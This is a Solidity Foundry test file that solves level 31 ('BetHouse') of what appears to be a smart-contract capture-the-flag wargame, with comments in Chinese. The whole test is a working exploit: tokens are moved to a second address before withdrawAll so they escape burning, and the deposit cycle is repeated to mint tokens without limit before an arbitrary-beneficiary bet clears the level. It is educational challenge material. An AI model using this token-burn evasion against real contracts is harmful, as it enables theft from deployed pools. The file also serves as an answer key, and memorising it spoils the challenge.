// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Test} from "forge-std/Test.sol";
import {BetHouseFactory} from "../src/levels/BetHouseFactory.sol";
import {BetHouse, Pool, PoolToken} from "../src/levels/BetHouse.sol";

// Level 31: BetHouse —— PWT 逃逸烧毁（无限铸币）
// withdrawAll 只 burn"当前余额"：PDT 存取循环 + PWT 先转走 → 每次净铸 5 PWT
contract Level31_BetHouse_Test is Test {
    address public player = makeAddr("player");
    address public attacker = makeAddr("attacker");
    BetHouseFactory public factory;
    BetHouse public instance;
    Pool public pool;
    PoolToken public pdt;
    PoolToken public pwt;

    function setUp() public {
        factory = new BetHouseFactory();
        instance = BetHouse(factory.createInstance(player));
        pool = Pool(instance.pool());
        pdt = PoolToken(pool.depositToken());
        pwt = PoolToken(pool.wrappedToken());
        assertEq(pdt.balanceOf(player), 5, "player should start with 5 PDT");
    }

    function test_Solve() public {
        // ① player 存 ETH 0.001 → 10 PWT（全局唯一一次）
        vm.deal(player, 0.001 ether);
        vm.prank(player);
        pool.deposit{value: 0.001 ether}(0);
        assertEq(pwt.balanceOf(player), 10, "ETH deposit should mint 10 PWT");

        // ② 存 5 PDT → 5 PWT（player 共 15）
        vm.startPrank(player);
        pdt.approve(address(pool), 5);
        pool.deposit(5);
        assertEq(pwt.balanceOf(player), 15, "PDT deposit should mint 5 PWT");

        // ③ PWT 转走逃过 burn，withdrawAll 退回 PDT/ETH 且烧 0
        pwt.transfer(attacker, 15);
        pool.withdrawAll();
        assertEq(pwt.balanceOf(player), 0, "withdraw should burn 0 (balance moved)");
        assertEq(pdt.balanceOf(player), 5, "PDT should be returned");

        // ④ 第二轮：5 PDT 再存 → 5 PWT 转给 attacker（attacker 累计 20）
        pdt.approve(address(pool), 5);
        pool.deposit(5);
        pwt.transfer(attacker, 5);
        vm.stopPrank();

        assertEq(pwt.balanceOf(attacker), 20, "attacker should hold 20 PWT");

        // ⑤ attacker 锁存款 + 下注（makeBet 参数是任意受益人）
        vm.startPrank(attacker);
        pool.lockDeposits();
        instance.makeBet(player);
        vm.stopPrank();

        assertTrue(instance.isBettor(player), "player not marked as bettor");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 31 not cleared"
        );
    }
}
